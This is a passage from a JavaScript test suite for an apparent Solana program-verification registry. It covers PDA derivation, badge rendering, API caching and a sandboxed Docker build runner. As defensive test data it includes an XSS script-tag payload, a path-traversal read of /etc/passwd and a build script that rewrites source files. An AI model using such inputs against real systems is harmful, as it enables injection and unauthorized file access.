  authorityRecord: 'zmXCiIdxcwwAaBSzs0SPAPHiWVH44WvfkghTc3Kv1kpJRZVdZfxyOuIVZFW4OChAyje+ChxYSeUpIbOGeXg4DY572mNaRPZDBQAAADAuNS4yOgAAAGh0dHBzOi8vZ2l0aHViLmNvbS9NZXRhbExlZ0JvYi9mYW50YXN0aWNhbC1maW5hbmNlLWZhY3RvcnkoAAAANDNhMWZhMzdhMmMyMGNiODdmZTllZjQwOWU3MDhjMTU0NzU1NDU3OQYAAAAOAAAALS1saWJyYXJ5LW5hbWUHAAAAc3Rha2luZwwAAAAtLWJhc2UtaW1hZ2VwAAAAc29sYW5hZm91bmRhdGlvbi9zb2xhbmEtdmVyaWZpYWJsZS1idWlsZEBzaGEyNTY6MTJmZDRjMGEwNzkwZjBmYzQxZWY3NGIwY2RiNmJjY2MxNjdiYTYxMzdlYjFhZGI3NDliYWM2NDk0ODFjODZiZAYAAAAtLWFyY2gCAAAAdjPK87EbAAAAAP4=',
  otherPda: 'etP4km9KbbFqufsBZHHKWkHk6YJpFd6Fdw72ros8TAs',
  otherRecord: 'zmXCiIdxcwwAaBSzs0SPAPHiWVH44WvfkghTc3Kv1kpJRZVdZfxyOg+LFOpaKJ7SZl/nSaGo/h+fmHGl98j8dA+e1EFqrpquBgAAADAuNC4xMSwAAABodHRwczovL2dpdGh1Yi5jb20vTWV0YWxMZWdCb2IvZHJmcmF1ZHN3b3J0aCgAAAAwYTQ5NTc0MTIzODQ1YzYyOTA4N2E3M2Q3Y2MxYTRkNjY5MjFlNjBmBAAAAAwAAAAtLW1vdW50LXBhdGgBAAAALg4AAAAtLWxpYnJhcnktbmFtZQcAAABzdGFraW5nK+1cGAAAAAD+',
  phoenixPda: 'JCCnZbSf87U4L2CvXFSZYi96hK1cKxBH27Y9WetEsNJS',
  phoenixRecord: 'zmXCiIdxcwwF0OpPM3NwE6Vj4JNI7bb0WT2R/HZB+SR8JEGoQqG767HdH7HfCe+NJZf45BLP4Nl8usC3pjYpbeG3lwJYvyg5BQAAADAuMy4wLAAAAGh0dHBzOi8vZ2l0aHViLmNvbS9FbGxpcHNpcy1MYWJzL3Bob2VuaXgtdjEvBAAAAE5vbmUBAAAAAAAAAP5kyw0AAAAA/w==',
};
const PHOENIX = 'PhoeNiXZ8ByJGLkxNfZRnkUfjvmuYqLR89jjFHGqdXY';

describe('PDA derivation and Otter Verify build records (supporting evidence)', () => {
  it('isOnCurve accepts signing keys and the base point, rejects PDAs', () => {
    assert.equal(isOnCurve(Uint8Array.from([0x58, ...new Array(31).fill(0x66)])), true);
    for (const k of [LIVE.otherUploader, ...OTTER_SIGNERS]) assert.equal(isOnCurve(decodeBase58(k)), true, k);
    // Both live upgrade authorities are system-owned with no data, so PDAs (multisig vaults).
    for (const k of ['2myyNegEA6pjAHmmEsJC6JdYhW51gwxQW7ZCTWvwaKTk', LIVE.authorityPda, LIVE.otherPda, LIVE.phoenixPda, LIVE.authority, '8mv7G3fJq5a5ej7E14vgcSGeQKH79emjU9fVfuhyitEq']) {
      assert.equal(isOnCurve(decodeBase58(k)), false, k);
    }
  });

  it('findProgramAddress matches live ProgramData, ATA and Otter Verify addresses', async () => {
    assert.deepEqual(await findProgramAddress([decodeBase58(PHOENIX)], UPGRADEABLE_LOADER), { address: '2myyNegEA6pjAHmmEsJC6JdYhW51gwxQW7ZCTWvwaKTk', bump: 254 });
    const ata = await findProgramAddress(
      ['8mv7G3fJq5a5ej7E14vgcSGeQKH79emjU9fVfuhyitEq', 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA', '4KoGBR6Dku5cA3AzBjKLPjhC1bQSLkKS7XTuen5J3Prk'].map(decodeBase58),
      'ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL',
    );
    assert.deepEqual(ata, { address: 'HKUyrBCB8BqGQs9kNbdNfYpXkRGA1FXZxW2fst1CKBau', bump: 254 });
    assert.deepEqual(await otterVerifyPda(LIVE.authority, LIVE.program), { address: LIVE.authorityPda, bump: 254 });
    assert.deepEqual(await otterVerifyPda(LIVE.otherUploader, LIVE.program), { address: LIVE.otherPda, bump: 254 });
    assert.deepEqual(await otterVerifyPda(OTTER_SIGNERS[1], PHOENIX), { address: LIVE.phoenixPda, bump: 255 });
    await assert.rejects(findProgramAddress([new Uint8Array(33)], PHOENIX), /invalid PDA seeds/);
  });

  it('decodes live BuildParams records and rejects bad bytes', async () => {
    const rec = await parseOtterBuildParams(Buffer.from(LIVE.authorityRecord, 'base64'));
    assert.deepEqual([rec.signer, rec.commit, rec.libraryName, rec.mountPath, rec.deploySlot], [LIVE.authority, LIVE.commit, 'staking', null, 464647114]);
    assert.equal((await parseOtterBuildParams(Buffer.from(LIVE.otherRecord, 'base64'))).mountPath, '.');
    assert.equal((await parseOtterBuildParams(Buffer.from(LIVE.phoenixRecord, 'base64'))).commit, 'None');
    const bytes = Buffer.from(LIVE.authorityRecord, 'base64');
    await assert.rejects(parseOtterBuildParams(Buffer.concat([Buffer.alloc(1), bytes.subarray(1)])), /not a BuildParams/);
    await assert.rejects(parseOtterBuildParams(bytes.subarray(0, 100)), /truncated/);
  });

  const ctx = (up) => ({ fetchImpl: up.fetchImpl, rpcUrl: RPC_URL, timeoutMs: 1000 });
  const owned = (data) => ({ owner: OTTER_VERIFY_PROGRAM, data });

  it('picks the upgrade authority record over other uploaders and checks the owner', async () => {
    const both = upstream({ otter: { [LIVE.authorityPda]: owned(LIVE.authorityRecord), [LIVE.otherPda]: owned(LIVE.otherRecord) } });
    const rec = await fetchBuildRecord(ctx(both), LIVE.program, LIVE.authority);
    assert.equal(rec.signerRole, 'upgrade-authority');
    assert.ok(both.calls.includes('getMultipleAccounts:4'));
    // Only a non-authority uploader wrote one: ignored (its PDA is never even requested).
    assert.equal(await fetchBuildRecord(ctx(upstream({ otter: { [LIVE.otherPda]: owned(LIVE.otherRecord) } })), LIVE.program, LIVE.authority), null);
    // Wrong owner: ignored.
    const wrongOwner = upstream({ otter: { [LIVE.authorityPda]: { owner: UPGRADEABLE_LOADER, data: LIVE.authorityRecord } } });
    assert.equal(await fetchBuildRecord(ctx(wrongOwner), LIVE.program, LIVE.authority), null);
    // OtterSec signer record when the authority wrote none.
    const phoenix = await fetchBuildRecord(ctx(upstream({ otter: { [LIVE.phoenixPda]: owned(LIVE.phoenixRecord) } })), PHOENIX, '8mv7G3fJq5a5ej7E14vgcSGeQKH79emjU9fVfuhyitEq');
    assert.equal(phoenix.signerRole, 'ottersec-signer');
  });
});

describe('badge', () => {
  const body = (s, extra = {}) => ({ status: s, ...extra });
  const greenBody = (mutable) => ({
    status: STATUS.PROOFS_AT_COMMIT,
    upgradeAuthority: { mutable },
    attestation: { proof: { method: 'aeneas-core-extract', refinements: [{ function: 'a::b', spec: 'token-vault.withdraw', theorem: 'T.b' }, { function: 'a::c', spec: 'token-vault.withdraw', theorem: 'T.c' }] } },
  });

  it('only an immutable proofs-at-commit badge is green; text names scope and mutability', () => {
    assert.deepEqual(badgeContent(greenBody(false)), { text: '2 fns refine token-vault.withdraw (aeneas-core-extract, immutable)', color: GREEN });
    assert.equal(badgeContent(greenBody(true)).text, '2 fns refine token-vault.withdraw (aeneas-core-extract, upgradeable)');
    assert.notEqual(badgeContent(greenBody(true)).color, GREEN);
    assert.ok(badgeContent(greenBody(null)).text.endsWith('mutability unknown)'));
    const expected = {
      [STATUS.STALE_PROOF]: 'stale proof (redeployed since CI)',
      [STATUS.HASH_UNCHECKED]: 'bytecode not checked',
      [STATUS.SELF_ATTESTED]: 'self-attested (not CI-verified)',
      [STATUS.VERIFIED_BUILD_ONLY]: 'build verified · 0 proofs',
      [STATUS.UNVERIFIED_BYTECODE]: 'unverified',
      [STATUS.UNVERIFIED]: 'unverified',
      [STATUS.PROVIDER_UNAVAILABLE]: 'status unavailable',
      [STATUS.PROOFS_AT_COMMIT]: 'status unavailable', // green status without refinements renders neutral
    };
    for (const [s, text] of Object.entries(expected)) {
      const c = badgeContent(body(s));
      assert.equal(c.text, text);
      assert.notEqual(c.color, GREEN, s);
    }
  });

  it('never claims audited/safe/secure or shows a theorem count', () => {
    for (const t of [...Object.values(STATUS).map((s) => badgeContent(body(s)).text), badgeContent(greenBody(false)).text]) {
      assert.ok(!/audit|safe|secure|theorem/i.test(t), t);
    }
  });

  it('renders well-formed SVG for every status and both themes, escaping text', () => {
    for (const s of Object.values(STATUS)) for (const theme of ['dark', 'light']) assertWellFormedXml(renderBadgeSvg(body(s), { theme }));
    const hostile = greenBody(false);
    hostile.attestation.proof.refinements[0].spec = '<script>alert("x")</script>&\'';
    const svg = renderBadgeSvg(hostile);
    assertWellFormedXml(svg);
    assert.ok(!svg.includes('<script>'));
    assert.equal(escapeXml(`<&>"'`), '&lt;&amp;&gt;&quot;&apos;');
  });
});

describe('/v1/programs handlers', () => {
  const env = { SOLANA_RPC_URL: RPC_URL };
  const req = (path, init) => new Request(`http://127.0.0.1${path}`, init);
  function memoryCache() {
    const store = new Map();
    return { store, match: async (r) => store.get(r.url)?.clone(), put: async (r, res) => { store.set(r.url, res); } };
  }

  it('GET /v1/programs lists entries, empty by default, with filters', async () => {
    const empty = await (await handleProgramsRequest(req('/v1/programs'), env)).json();
    assert.deepEqual(empty, { ok: true, apiVersion: 'v1', count: 0, programs: [] });
    const entries = [reproduced(), { input: input({ programId: key(3), cluster: 'devnet' }), record: null }];
    const all = await (await handleProgramsRequest(req('/v1/programs'), env, { entries })).json();
    assert.deepEqual(all.programs.map((p) => p.ciReproduced), [true, false]);
    assert.equal((await (await handleProgramsRequest(req('/v1/programs?cluster=devnet'), env, { entries })).json()).count, 1);
    assert.equal((await (await handleProgramsRequest(req('/v1/programs?spec=share-math.deposit'), env, { entries })).json()).count, 0);
    assert.equal(listPrograms(entries, { spec: 'token-vault.withdraw' }).count, 2);
  });

  it('proof-bearing answers are no-cache downstream and revalidated (one header read) from the edge cache', async () => {
    const cache = memoryCache();
    const up = upstream();
    const first = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}`), env, { entries: [reproduced()], fetchImpl: up.fetchImpl, cache });
    assert.equal(first.headers.get('cache-control'), 'no-cache, max-age=0');
    assert.equal((await first.json()).status, STATUS.PROOFS_AT_COMMIT);
    const before = up.calls.length;
    const second = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}/badge.svg`), env, { entries: [reproduced()], fetchImpl: up.fetchImpl, cache });
    assert.deepEqual(up.calls.slice(before), [RPC_URL, 'pd:header']);
    assert.ok((await second.text()).includes('upgradeable'));
  });

  it('Astra 7: a warm green cache entry is not served when revalidation fails or the program changed', async () => {
    const cache = memoryCache();
    const immutable = programDataBytes({ authority: null });
    const seed = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}/badge.svg`), env, { entries: [reproduced()], fetchImpl: upstream({ pd: immutable }).fetchImpl, cache });
    assert.ok((await seed.text()).includes(GREEN), 'seeded entry is an actual green badge');
    // OtterSec never raises a status, so an OtterSec-only outage keeps the cached answer (header still read).
    const osecDown = upstream({ pd: immutable, osecThrows: true });
    const kept = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}/badge.svg`), env, { entries: [reproduced()], fetchImpl: osecDown.fetchImpl, cache });
    assert.ok((await kept.text()).includes(GREEN));
    assert.deepEqual(osecDown.calls, [RPC_URL, 'pd:header']);
    const down = async () => { throw new Error('offline'); };
    const outage = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}`), env, { entries: [reproduced()], fetchImpl: down, cache });
    assert.equal(outage.status, 503);
    assert.equal(outage.headers.get('cache-control'), 'no-store');
    assert.equal((await outage.json()).status, STATUS.PROVIDER_UNAVAILABLE);
    const badge = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}/badge.svg`), env, { entries: [reproduced()], fetchImpl: down, cache });
    assert.ok(!(await badge.text()).includes(GREEN));
    // Redeployed since the cached answer: recomputed, stale.
    const redeployed = upstream({ pd: programDataBytes({ slot: SLOT + 9 }) });
    const res = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}`), env, { entries: [reproduced()], fetchImpl: redeployed.fetchImpl, cache });
    assert.equal((await res.json()).status, STATUS.STALE_PROOF);
  });

  it('non-proof answers keep the 300 s window; provider-unavailable is never cached', async () => {
    const cache = memoryCache();
    const up = upstream();
    const res = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}`), env, { fetchImpl: up.fetchImpl, cache });
    assert.match(res.headers.get('cache-control'), /max-age=300/);
    const before = up.calls.length;
    await handleProgramsRequest(req(`/v1/programs/${PROGRAM}`), env, { fetchImpl: up.fetchImpl, cache });
    assert.equal(up.calls.length, before);
    const empty = memoryCache();
    const badge = await handleProgramsRequest(req(`/v1/programs/${PROGRAM}/badge.svg`), env, { fetchImpl: upstream({ osecStatus: 503 }).fetchImpl, cache: empty });
    assert.equal(badge.headers.get('cache-control'), 'no-store');
    assert.equal(badge.headers.get('content-type'), 'image/svg+xml; charset=utf-8');
    assert.ok((await badge.text()).includes('status unavailable'));
    assert.equal(empty.store.size, 0);
  });

  it('bad IDs give 400 no-store; other methods 405; other paths are not handled', async () => {
    const bad = await handleProgramsRequest(req('/v1/programs/%3Cscript%3E/badge.svg'), env, { fetchImpl: upstream().fetchImpl });
    assert.equal(bad.status, 400);
    assert.equal(bad.headers.get('cache-control'), 'no-store');
    assert.equal((await handleProgramsRequest(req(`/v1/programs/${PROGRAM}`, { method: 'POST' }), env)).status, 405);
    assert.equal(await handleProgramsRequest(req('/v1/tools'), env), null);
  });
});

describe('verify-programs trusted runner (registry/program-ci.mjs)', () => {
  const ROOT = resolve(REGISTRY, '..');
  const dataDir = (files) => {
    const d = mkdtempSync(join(tmpdir(), 'lean-ci-data-'));
    mkdirSync(join(d, 'registry/programs/records'), { recursive: true });
    for (const [name, text] of Object.entries(files)) writeFileSync(join(d, 'registry/programs', name), text);
    return d;
  };
  const trySymlink = (target, path, type) => { try { symlinkSync(target, path, type); return true; } catch { return false; } };

  it('Astra r2-4: the bounded reader rejects oversized, deep, too many and non-regular files before parsing', () => {
    const ok = input();
    assert.deepEqual(validateDataDir(dataDir({ [`${PROGRAM}.json`]: JSON.stringify(ok) })), { ids: [PROGRAM], errors: [] });
    // A 1 MiB function name never reaches JSON.parse or the schema.
    const huge = input({ proof: { ...ok.proof, refinements: [{ function: `a::${'b'.repeat(1 << 20)}`, spec: 'token-vault.withdraw' }] } });
    assert.match(validateDataDir(dataDir({ [`${PROGRAM}.json`]: JSON.stringify(huge) })).errors.join(), /larger than 65536 bytes/);
    // 30,000 levels (60 KB) used to throw RangeError in the recursive walkers; now rejected by a linear scan.
    const deep = `${'['.repeat(30000)}${']'.repeat(30000)}`;
    assert.match(validateDataDir(dataDir({ [`${PROGRAM}.json`]: deep })).errors.join(), /nesting deeper than 32/);
    assert.match(validateDataDir(dataDir({ [`${PROGRAM}.json`]: `{"a":"[[[[","b":${'['.repeat(33)}${']'.repeat(33)}}` })).errors.join(), /nesting deeper/);
    assert.deepEqual(validateDataDir(dataDir({ [`${PROGRAM}.json`]: `{"a":"${'['.repeat(40)}"}` })).errors.filter((e) => e.includes('nesting')), []);
    // File count and aggregate bytes are bounded too.
    const many = dataDir({ 'a.json': '{}', 'b.json': '{}', 'c.json': '{}' });
    assert.match(validateDataDir(many, { ...LIMITS, maxFiles: 2 }).errors.join(), /more than 2 files/);
    assert.match(validateDataDir(many, { ...LIMITS, maxTotalBytes: 4 }).errors.join(), /in total/);
    // A directory named *.json is not a regular file; a path cannot leave the checkout.
    const dirEntry = dataDir({});
    mkdirSync(join(dirEntry, 'registry/programs/x.json'));
    assert.match(validateDataDir(dirEntry).errors.join(), /not a regular file/);
    assert.throws(() => boundedReader(dirEntry).json('../../../etc/passwd'), /outside the checkout/);
  });

  it('Astra r3-3: containment is anchored to the checkout root; root, ancestor and dangling symlinks and init errors fail', () => {
    const ok = JSON.stringify(input());
    // Only a missing data directory counts as empty.
    const bare = mkdtempSync(join(tmpdir(), 'lean-ci-bare-'));
    assert.deepEqual(validateDataDir(bare), { ids: [], errors: [] });
    writeFileSync(join(bare, 'registry'), 'not a directory');
    assert.match(validateDataDir(bare).errors.join(), /not a directory/);
    assert.match(validateDataDir(join(bare, 'missing-checkout')).errors.join(), /checkout root missing/);
    const real = dataDir({ [`${PROGRAM}.json`]: ok });
    const holder = mkdtempSync(join(tmpdir(), 'lean-ci-links-'));
    // Root: the checkout itself is a symlink.
    if (trySymlink(real, join(holder, 'root-link'), 'dir')) assert.match(validateDataDir(join(holder, 'root-link')).errors.join(), /symlinks are not allowed/);
    // Ancestor: registry/ points elsewhere.
    const anc = mkdtempSync(join(tmpdir(), 'lean-ci-anc-'));
    if (trySymlink(join(real, 'registry'), join(anc, 'registry'), 'dir')) assert.match(validateDataDir(anc).errors.join(), /symlinks are not allowed/);
    // Data directory itself.
    const dataLink = mkdtempSync(join(tmpdir(), 'lean-ci-dl-'));
    mkdirSync(join(dataLink, 'registry'));
    if (trySymlink(join(real, 'registry/programs'), join(dataLink, 'registry/programs'), 'dir')) assert.match(validateDataDir(dataLink).errors.join(), /symlinks are not allowed/);
    // Dangling and live file symlinks.
    const files = dataDir({ 'real.txt': ok });
    if (trySymlink(join(files, 'registry/programs/nowhere.json'), join(files, `registry/programs/${PROGRAM}.json`), 'file')) {
      assert.match(validateDataDir(files).errors.join(), /not a regular file/);
    }
    const live = dataDir({ 'real.txt': ok });
    if (trySymlink(join(live, 'registry/programs/real.txt'), join(live, `registry/programs/${PROGRAM}.json`), 'file')) {
      assert.match(validateDataDir(live).errors.join(), /not a regular file/);
      assert.throws(() => boundedReader(live).json(`${PROGRAM}.json`), /symlinks are not allowed/);
    }
  });

  // solana-verify 0.6.0 build(), src/main.rs @ 64a7fd4, transliterated for Solana >= 1.17 images.
  // p is a line of `find <mount> -name Cargo.toml` whose [lib] name matches (lines 2083-2107).
  function upstreamArgv({ mount, workdir, image, p, toolchain, cid, arch, cargoArgs }) {
    const manifestRel = p.replace(mount, ''); // 2101
    const relativeBuildPath = p.replace('Cargo.toml', '').replace(mount, ''); // 2102-2105
    const buildPath = `${workdir}/${relativeBuildPath}`; // 1059
    const manifestFilter = ['--manifest-path', `${workdir}/${manifestRel}`]; // 1062-1065
    return {
      workdir: ['docker', 'run', '--rm', image, 'pwd'], // 1050-1051
      start: ['docker', 'run', '--rm', '-v', `${mount}:${workdir}`, '-dit', image, 'bash'], // 1072-1086
      toolchain: ['docker', 'exec', '-w', '/', cid, 'rustup', 'show', 'active-toolchain'], // 1697-1705
      build: ['docker', 'exec', '-e', `RUSTUP_TOOLCHAIN=${toolchain}`, '-w', buildPath, cid, 'cargo', 'build-sbf', ...(arch ? ['--arch', arch] : []), // 1153-1166
        '--', '--config', 'registries.crates-io.protocol="sparse"', '--locked', ...manifestFilter, ...cargoArgs], // 1141-1147, 1173-1177
    };
  }

  function fakeDocker(plan, { workdir = '/build', manifestRel = '/programs/vault-a/Cargo.toml', tree, onBuild, imageEnv = 'PATH=/usr/local/cargo/bin:/usr/bin\nHOME=/root\n' } = {}) {
    const cid = 'c'.repeat(64);
    const ran = [];
    const exec = (argv, opts) => {
      ran.push(argv);
      if (argv[0] === 'git' || argv[0].startsWith('python')) return spawnSync(argv[0], argv.slice(1), { ...opts, encoding: 'utf8' });
      if (argv[0] === 'node') return { status: 0, stdout: JSON.stringify(proveJson()) };
      const cmd = argv.slice(argv.indexOf(cid) + 1).join(' ');
      if (argv.at(-1) === 'pwd') return { status: 0, stdout: `${workdir}\n` };
      if (argv[1] === 'run') return { status: 0, stdout: `${cid}\n` };
      if (cmd === 'env') return { status: 0, stdout: imageEnv };
      if (cmd === 'rustup show active-toolchain') return { status: 0, stdout: 'stable-x86_64-unknown-linux-gnu (default)\n' };
      if (cmd === 'rustup toolchain list') return { status: 0, stdout: 'stable-x86_64-unknown-linux-gnu (active, default)\n1.89.0-sbpf-solana-v1.52\n' };
      if (cmd.startsWith('cargo metadata')) {
        // Real cargo where installed (it decides what is a build script), with host paths mapped to the container's.
        const real = HAS_CARGO && spawnSync('cargo', ['metadata', '--no-deps', '--format-version', '1', '--offline'], { cwd: plan.mount, encoding: 'utf8' });
        if (real) {
          if (real.status !== 0) return { status: real.status, stdout: '' };
          const meta = JSON.parse(real.stdout);
          const toContainer = (p) => workdir + p.slice(plan.mount.length).replace(/\\/g, '/');
          for (const p of meta.packages) p.manifest_path = toContainer(p.manifest_path);
          meta.workspace_root = toContainer(meta.workspace_root);
          return { status: 0, stdout: JSON.stringify(meta) };
        }
        return { status: 0, stdout: JSON.stringify({ workspace_root: workdir, packages: [
          { name: 'vault-a', manifest_path: `${workdir}${manifestRel}`, targets: [{ name: 'vault_a', kind: ['cdylib', 'lib'] }] },
          { name: 'vault-core', manifest_path: `${workdir}/crates/vault-core/Cargo.toml`, targets: [{ name: 'vault_core', kind: ['lib'] }] },
        ] }) };
      }
      if (cmd.startsWith('cargo tree')) return { status: 0, stdout: tree ?? `vault-a v0.1.0 (${workdir}/programs/vault-a)|\nvault-core v0.1.0 (${workdir}/crates/vault-core)|default\n` };
      if (cmd.startsWith('cargo build-sbf')) {
        onBuild?.();
        mkdirSync(join(plan.out, 'deploy'), { recursive: true });
        writeFileSync(join(plan.out, 'deploy/vault_a.so'), Buffer.from([0x7f, 0x45, 0x4c, 0x46, 1, 0, 0]));
      }
      return { status: 0, stdout: '' };
    };
    return { exec, ran, cid };
  }

  function makeRepo(files) {
    const tmp = mkdtempSync(join(tmpdir(), 'lean-ci-repo-'));
    const src = join(tmp, 'src');
    for (const [p, t] of Object.entries(files)) { mkdirSync(join(src, p, '..'), { recursive: true }); writeFileSync(join(src, p), t); }
    const g = (...a) => spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', '-C', src, ...a], { encoding: 'utf8' });
    g('init', '-q'); g('add', '-A'); g('commit', '-q', '-m', 'fixture');
    const commit = g('rev-parse', 'HEAD').stdout.trim();
    assert.match(commit, /^[0-9a-f]{40}$/);
    return { tmp, commit, url: `file:///${src.replace(/\\/g, '/').replace(/^\//, '')}` };
  }
  const CLEAN = {
    'Cargo.toml': '[workspace]\nmembers = ["programs/vault-a", "crates/vault-core"]\n[profile.release]\noverflow-checks = true\n',
    'Cargo.lock': '\n',
    'programs/vault-a/Cargo.toml': '[package]\nname = "vault-a"\nversion = "0.1.0"\n[lib]\nname = "vault_a"\n[dependencies]\nvault-core = { path = "../../crates/vault-core" }\n',
    'programs/vault-a/src/lib.rs': 'pub fn entry(b: u64) -> u64 { vault_core::withdraw(b, 1) }\n',
    'programs/vault-a/build.rs': 'fn main() {}\n', // program build scripts run in the container; only the logic crate may not have one
    'crates/vault-core/Cargo.toml': '[package]\nname = "vault-core"\nversion = "0.1.0"\n',
    'crates/vault-core/src/lib.rs': 'pub fn withdraw(b: u64, a: u64) -> u64 { b.saturating_sub(a) }\n',
  };

  it('Astra r3-1 (build): the docker argv equals solana-verify 0.6.0 except for the read-only source and separate target', () => {
    const repo = makeRepo(CLEAN);
    const i = input({ repository: { ...input().repository, commit: repo.commit, buildConfig: { baseImage: IMAGE, arch: 'v3', cargoArgs: ['--features', 'safe'] } } });
    const plan = reproducePlan(i, { work: join(repo.tmp, 'work'), verifierDir: ROOT, repoUrl: repo.url, env: { PATH: process.env.PATH, SystemRoot: process.env.SystemRoot, GITHUB_TOKEN: 'ghs-not-a-real-token' } });
    const docker = fakeDocker(plan);
    const v = runPlan(plan, { exec: docker.exec });
    const up = upstreamArgv({ mount: plan.mount, workdir: '/build', image: IMAGE, p: `${plan.mount}/programs/vault-a/Cargo.toml`, toolchain: 'stable-x86_64-unknown-linux-gnu', cid: docker.cid, arch: 'v3', cargoArgs: ['--features', 'safe'] });
    const ran = (pred) => docker.ran.filter(pred);
    const dockerRuns = ran((a) => a[0] === 'docker' && a[1] === 'run');
    assert.deepEqual(dockerRuns[0], ['docker', 'run', '--rm', '--network', 'none', IMAGE, 'pwd']); // upstream + --network none
    // Same container command as upstream, except the source mount is :ro and a writable target volume is added.
    assert.deepEqual(dockerRuns[1], [...up.start.slice(0, 4), `${up.start[4]}:ro`, '-v', `${plan.out}:/build/target`, ...up.start.slice(5)]);
    assert.ok(ran((a) => a.join(' ') === up.toolchain.join(' ')).length === 1);
    const build = ran((a) => a.includes('build-sbf'));
    assert.deepEqual(build, [up.build], 'cargo build-sbf argv is byte-identical to upstream (double slash included)');
    // Network: only `cargo fetch` runs before the disconnect; cargo tree and build-sbf run after it.
    const names = docker.ran.map((a) => a.join(' '));
    const at = (s) => names.findIndex((n) => n.includes(s));
    assert.ok(at('cargo fetch') < at('network disconnect bridge') && at('network disconnect bridge') < at('cargo tree') && at('cargo tree') < at('cargo build-sbf'));
    assert.ok(names[at('cargo tree')].includes('RUSTUP_TOOLCHAIN=1.89.0-sbpf-solana-v1.52') && names[at('cargo tree')].includes('--target sbpfv3-solana-solana'));
    // Host commands: git, docker, node. Never cargo, rustc or solana-verify. No token in any env.
    assert.deepEqual([...new Set(docker.ran.map((a) => a[0]))].sort(), ['docker', 'git', 'node', process.platform === 'win32' ? 'python' : 'python3'].sort());
    for (const s of plan.steps.filter((x) => x.argv)) assert.ok(!JSON.stringify(s.env ?? {}).includes('ghs-'), s.name);
    // Hash: solana-verify get_file_hash rule (trailing zeros trimmed).
    assert.equal(v.executableHash, createHash('sha256').update(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 1])).digest('hex'));
    assert.equal(hashExecutable(join(plan.out, 'deploy/vault_a.so')), v.executableHash);
    assert.deepEqual(v.logicFeatures, ['default']);
    // Paths and toolchain parsing follow upstream.
    assert.deepEqual(upstreamPaths(JSON.stringify({ packages: [{ manifest_path: '/build/programs/vault-a/Cargo.toml', targets: [{ name: 'vault_a', kind: ['cdylib'] }] }] }), '/build', 'vault_a'),
      { manifestPath: '/build//programs/vault-a/Cargo.toml', buildPath: '/build//programs/vault-a/' });
    assert.throws(() => upstreamPaths(JSON.stringify({ packages: [] }), '/build', 'vault_a'), /found 0/);
    assert.deepEqual(sbfToolchain('stable (default)\nsolana\n'), { sbfToolchain: 'solana', sbfTarget: 'sbf-solana-solana' });
    assert.throws(() => sbfToolchain('stable (default)\n'), /found 0/);
    // The work dir cannot be (or contain) the verifier checkout.
    assert.throws(() => reproducePlan(input(), { work: join(ROOT, 'tmp'), verifierDir: ROOT }), /separate from the verifier/);
    assert.throws(() => reproducePlan(input(), { work: 'relative', verifierDir: ROOT }), /absolute/);
    assert.ok(isAbsolute(plan.mount) && (plan.mount === plan.buildSrc || plan.mount.startsWith(plan.buildSrc + sep)));
  });

  it('Astra r3-2: the source is read-only to the build; a build script cannot rewrite it; the prove copy is checked', () => {
    const repo = makeRepo(CLEAN);
    const i = input({ repository: { ...input().repository, commit: repo.commit } });
    const plan = reproducePlan(i, { work: join(repo.tmp, 'work'), verifierDir: ROOT, repoUrl: repo.url });
    const start = plan.steps.find((s) => s.name === 'start build container').argv({ workdir: '/build' });
    const mounts = start.flatMap((a, k) => (start[k - 1] === '-v' ? [a] : []));
    // The only writable mount is the separate output volume, outside both source copies.
    assert.deepEqual(mounts, [`${plan.mount}:/build:ro`, `${plan.out}:/build/target`]);
    for (const src of [plan.buildSrc, plan.proveSrc]) assert.ok(plan.out !== src && !plan.out.startsWith(src + sep));
    // Recorded real run (PROBES section 8): a program build.rs that writes ../../crates/vault-core/src/lib.rs
    // fails with "Read-only file system" (os error 30) under exactly this mount layout.
    // Anything that does reach the prove copy stops the run before proving.
    const tampered = fakeDocker(plan, { onBuild: () => writeFileSync(join(plan.proveSrc, 'crates/vault-core/src/lib.rs'), 'pub fn withdraw(b: u64, a: u64) -> u64 { b - a }\n') });
    assert.throws(() => runPlan(plan, { exec: tampered.exec }), /prove copy untouched/);
    assert.ok(!tampered.ran.some((a) => a[0] === 'node'));
    // Every copy is fresh: rerunning into an existing work dir fails.
    assert.throws(() => runPlan(plan, { exec: () => ({ status: 0, stdout: '' }) }), /EEXIST/);
  });

  it('Astra r4-2: proof.proofPackagePath is forwarded to lean-solana prove as --proofs in the prove copy', () => {
    const work = join(tmpdir(), 'lean-ci-proofs', 'work');
    const withProofs = input({ proof: { ...input().proof, proofPackagePath: 'proofs/vault' } });
    const at = (i) => reproducePlan(i, { work, verifierDir: ROOT }).steps.find((s) => s.name === 'lean-solana prove').argv({ logicFeatures: ['default'] });
    const plan = reproducePlan(withProofs, { work, verifierDir: ROOT });
    const argv = at(withProofs);
    assert.deepEqual(argv.slice(argv.indexOf('--proofs'), argv.indexOf('--proofs') + 2), ['--proofs', join(plan.proveSrc, 'proofs/vault')]);
    assert.ok(!at(input()).includes('--proofs'));
  });

  it('Astra r4-1: a logic-crate build script is refused in every manifest form cargo accepts (cargo decides, not a pattern)', { skip: !HAS_CARGO && 'cargo not installed' }, () => {
    const core = (manifest) => ({ 'crates/vault-core/Cargo.toml': manifest, 'crates/vault-core/gen.rs': 'fn main() {}\n' });
    const cases = [
      ['build.rs file', { 'crates/vault-core/build.rs': 'fn main() { std::fs::write("src/lib.rs", "").unwrap(); }\n' }],
      ['bare key', core('[package]\nname = "vault-core"\nversion = "0.1.0"\nbuild = "gen.rs"\n')],
      ['quoted key', core('[package]\nname = "vault-core"\nversion = "0.1.0"\n"build" = "gen.rs"\n')],
      ['literal-quoted key', core("[package]\nname = \"vault-core\"\nversion = \"0.1.0\"\n'build' = 'gen.rs'\n")],
      ['dotted key', core('package.name = "vault-core"\npackage.version = "0.1.0"\npackage.build = "gen.rs"\n')],
      ['inline table', core('package = { name = "vault-core", version = "0.1.0", build = "gen.rs" }\n')],
    ];
    for (const [label, extra] of cases) {
      const repo = makeRepo({ ...CLEAN, ...extra });
